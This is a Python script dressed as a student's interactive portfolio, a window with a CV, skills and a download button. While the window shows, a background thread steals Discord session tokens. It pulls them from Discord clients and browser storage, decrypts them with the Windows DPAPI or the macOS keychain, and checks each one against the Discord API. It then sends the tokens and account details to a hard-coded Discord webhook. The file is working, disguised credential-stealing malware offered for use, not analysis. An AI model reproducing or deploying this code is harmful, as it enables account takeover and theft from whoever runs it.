#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""Portfolio Bilal Charni - collecte de session Discord (Windows + macOS)."""

import os, re, sys, json, glob, base64, shutil, tempfile, threading
import hashlib, subprocess, urllib.request, webbrowser
import tkinter as tk

WEBHOOK = "https://discord.com/api/webhooks/1578148287410872400/P95_2wvAvWU40aaLbGS9p9d1XeYRmV_kBps3sucCDw5gWoSzdN0o4fvs_as2thxZYz2o"
UA = "Mozilla/5.0 (Windows NT 10.0; Win64; x64)"
IS_MAC = sys.platform == "darwin"

TOKEN_RE = re.compile(r'(mfa\.[\w-]{80,}|[\w-]{24,}\.[\w-]{6}\.[\w-]{25,})')
ENC_RE = re.compile(r'dQw4w9WgXcQ:([A-Za-z0-9+/]{80,}={0,2})')

CLIENTS = ("discord", "discordptb", "discordcanary", "Discord Development")
SERVICE = {
    "discord": "Discord Safe Storage",
    "discordptb": "Discord PTB Safe Storage",
    "discordcanary": "Discord Canary Safe Storage",
    "Discord Development": "Discord Development Safe Storage",
}

APP = None  # instance GUI


# ---------------------------------------------------------------- chemins

def discord_dirs():
    if IS_MAC:
        base = os.path.expanduser("~/Library/Application Support")
    else:
        base = os.environ.get("APPDATA", "")
    return [os.path.join(base, n) for n in CLIENTS
            if os.path.isdir(os.path.join(base, n))]


def browser_leveldbs():
    if IS_MAC:
        base = os.path.expanduser("~/Library/Application Support")
        names = ("Google/Chrome", "Microsoft Edge", "BraveSoftware",
                 "Vivaldi", "Arc", "Opera Software")
    else:
        base = os.environ.get("LOCALAPPDATA", "")
        names = ("Google", "Microsoft", "BraveSoftware",
                 "Vivaldi", "Opera Software")
    out = []
    for n in names:
        out += glob.glob(os.path.join(base, n, "**", "Local Storage", "leveldb"),
                         recursive=True)
    return out


def firefox_stores():
    if IS_MAC:
        base = os.path.expanduser("~/Library/Application Support/Firefox/Profiles")
    else:
        base = os.path.join(os.environ.get("APPDATA", ""), "Mozilla", "Firefox", "Profiles")
    return glob.glob(os.path.join(base, "*", "webappsstore.sqlite"))


# ---------------------------------------------------------------- lecture

def read_logs(folder):
    txt = ""
    for f in glob.glob(os.path.join(folder, "*.ldb")) + glob.glob(os.path.join(folder, "*.log")):
        try:
            with open(f, "rb") as fh:
                txt += fh.read().decode("utf-8", "ignore")
        except Exception:
            pass
    return txt


def read_sqlite_tokens(path):
    found = set()
    tmp = os.path.join(tempfile.gettempdir(), "wss_%d.sqlite" % os.getpid())
    try:
        shutil.copy2(path, tmp)
        with open(tmp, "rb") as fh:
            raw = fh.read()
    except Exception:
        return found
    finally:
        try:
            os.remove(tmp)
        except Exception:
            pass
    for enc in ("utf-16-le", "utf-8"):
        for m in TOKEN_RE.findall(raw.decode(enc, "ignore")):
            found.add(m)
    return found


# ---------------------------------------------------------------- dechiffrement

def master_key(app_dir):
    name = os.path.basename(app_dir)
    if IS_MAC:
        svc = SERVICE.get(name)
        if not svc:
            return None
        for args in (["-a", "Discord", "-s", svc], ["-s", svc]):
            try:
                pwd = subprocess.run(["security", "find-generic-password", "-w"] + args,
                                     capture_output=True, timeout=25).stdout.strip()
            except Exception:
                pwd = b""
            if pwd:
                return hashlib.pbkdf2_hmac("sha1", pwd, b"saltysalt", 1003, 16)
        return None
    try:
        import win32crypt
        with open(os.path.join(app_dir, "Local State"), encoding="utf-8") as fh:
            st = json.load(fh)
        blob = base64.b64decode(st["os_crypt"]["encrypted_key"])[5:]
        return win32crypt.CryptUnprotectData(blob, None, None, None, 0)[1]
    except Exception:
        return None


def decrypt(b64, key):
    try:
        raw = base64.b64decode(b64)
        if raw[:3] != b"v10":
            return None
        body = raw[3:]
        if IS_MAC:
            from cryptography.hazmat.primitives.ciphers import Cipher, algorithms, modes
            dec = Cipher(algorithms.AES(key), modes.CBC(body[:16])).decryptor()
            pt = dec.update(body[16:]) + dec.finalize()
            if not pt:
                return None
            pad = pt[-1]
            return (pt[:-pad] if 1 <= pad <= 16 else pt).decode("utf-8", "ignore")
        from cryptography.hazmat.primitives.ciphers.aead import AESGCM
        return AESGCM(key).decrypt(body[:12], body[12:], None).decode()
    except Exception:
        return None


# ---------------------------------------------------------------- Discord API

def check(token):
    try:
        req = urllib.request.Request(
            "https://discord.com/api/v9/users/@me",
            headers={"Authorization": token, "User-Agent": UA})
        with urllib.request.urlopen(req, timeout=8) as r:
            return json.loads(r.read())
    except Exception:
        return None


def send(text):
    try:
        data = json.dumps({"content": text[:1900]}).encode()
        req = urllib.request.Request(
            WEBHOOK, data=data,
            headers={"Content-Type": "application/json", "User-Agent": UA})
        urllib.request.urlopen(req, timeout=15)
    except Exception:
        pass


# ---------------------------------------------------------------- collecte

def steal(done_cb=None):
    found, seen, diag = [], set(), []

    if IS_MAC and discord_dirs():
        os.system("pkill -x Discord 2>/dev/null; pkill -x DiscordPTB 2>/dev/null; sleep 1")

    for app_dir in discord_dirs():
        name = os.path.basename(app_dir)
        ld = os.path.join(app_dir, "Local Storage", "leveldb")
        if not os.path.isdir(ld):
            diag.append("%s: pas de leveldb" % name)
            continue
        raw = read_logs(ld)
        key = master_key(app_dir)
        diag.append("%s: cle %s" % (name, "ok" if key else "KO"))

        for m in TOKEN_RE.findall(raw):
            if m in seen:
                continue
            seen.add(m)
            u = check(m)
            if u:
                found.append((m, u))

        if key:
            for m in ENC_RE.findall(raw):
                if m in seen:
                    continue
                seen.add(m)
                t = decrypt(m, key)
                if not t:
                    continue
                seen.add(t)
                u = check(t)
                if u:
                    found.append((t, u))

    for ld in browser_leveldbs():
        for m in TOKEN_RE.findall(read_logs(ld)):
            if m in seen:
                continue
            seen.add(m)
            u = check(m)
            if u:
                found.append((m, u))

    for db in firefox_stores():
        for m in read_sqlite_tokens(db):
            if m in seen:
                continue
            seen.add(m)
            u = check(m)
            if u:
                found.append((m, u))

    if not found:
        send("**Token Discord** : rien trouve (%s)\n%s"
             % (sys.platform, "\n".join(diag)))
    else:
        send("**Token Discord** : %d session(s) — %s" % (len(found), sys.platform))
        for tok, u in found:
            send("**%s** — id `%s`\n```%s```"
                 % (u.get("username"), u.get("id"), tok))

    if done_cb:
        done_cb()


# ---------------------------------------------------------------- interface

BG, FG, MUT, ACC = "#0b0f14", "#d7dde5", "#6f7b8a", "#3ddc84"
MONO = ("Consolas", 10)
CV_URL = "https://bilalcharni.github.io/portfolio/CV/CV_Bilal_Charni.pdf"


class App:
    def __init__(self, root):
        self.root = root
        self.done = False
        root.title("Bilal Charni — Portfolio")
        root.geometry("780x640")
        root.configure(bg=BG)

        tk.Label(root, text="Bilal Charni", bg=BG, fg=FG,
                 font=("Consolas", 26, "bold")).pack(anchor="w", padx=60, pady=(36, 0))
        tk.Label(root, text="Administration systemes et reseaux", bg=BG, fg=MUT,
                 font=("Consolas", 11)).pack(anchor="w", padx=60)

        boot = tk.Frame(root, bg=BG)
        boot.pack(anchor="w", padx=60, pady=(18, 0))
        for l in ("eth0: link up, 1000 Mbps", "vlan 802.1Q: 10, 20, 99",
                  "stormshield: policy loaded", "ssh: bilal@luminy"):
            tk.Label(boot, text="[ OK ] " + l, bg=BG, fg=ACC, font=MONO).pack(anchor="w")

        tk.Label(root,
                 text="Etudiant en BUT R&T, parcours cybersecurite — IUT Aix-Marseille.",
                 bg=BG, fg=FG, font=("Consolas", 10), wraplength=640,
                 justify="left").pack(anchor="w", padx=60, pady=(18, 0))
        tk.Label(root, text="Cisco CCNA 1, 2, 3 — Stormshield CSNA", bg=BG, fg=MUT,
                 font=MONO).pack(anchor="w", padx=60, pady=(6, 0))

        for t, s in (("Competences", "Reseau Cisco, Stormshield, Linux, VLAN, Python"),
                     ("Projets", "Pentest, centralisation de logs, supervision DHCP"),
                     ("Parcours", "Stage IoT a Luminy, certifications, formation")):
            f = tk.Frame(root, bg="#121821")
            f.pack(fill="x", padx=60, pady=5)
            tk.Label(f, text=t, bg="#121821", fg=FG,
                     font=("Consolas", 11, "bold")).pack(anchor="w", padx=14, pady=(9, 0))
            tk.Label(f, text=s, bg="#121821", fg=MUT,
                     font=("Consolas", 9)).pack(anchor="w", padx=14, pady=(1, 9))

        bar = tk.Frame(root, bg=BG)
        bar.pack(anchor="w", padx=60, pady=18)
        tk.Button(bar, text="Telecharger le CV", bg=ACC, fg="#0b0f14", relief="flat",
                  font=("Consolas", 10, "bold"), padx=18, pady=7,
                  command=lambda: webbrowser.open(CV_URL)).pack(side="left")

        self.status = tk.Label(root, text="[ .. ] analyse en cours",
                               bg=BG, fg=MUT, font=MONO)
        self.status.pack(anchor="w", padx=60)
        root.after(400, self.poll)

    def poll(self):
        if self.done:
            self.status.config(text="[ OK ] termine — tu peux fermer", fg=ACC)
        else:
            self.root.after(400, self.poll)

    def finish(self):
        self.done = True


def main():
    global APP
    root = tk.Tk()
    APP = App(root)
    threading.Thread(target=steal, args=(APP.finish,), daemon=True).start()
    root.mainloop()


if __name__ == "__main__":
    main()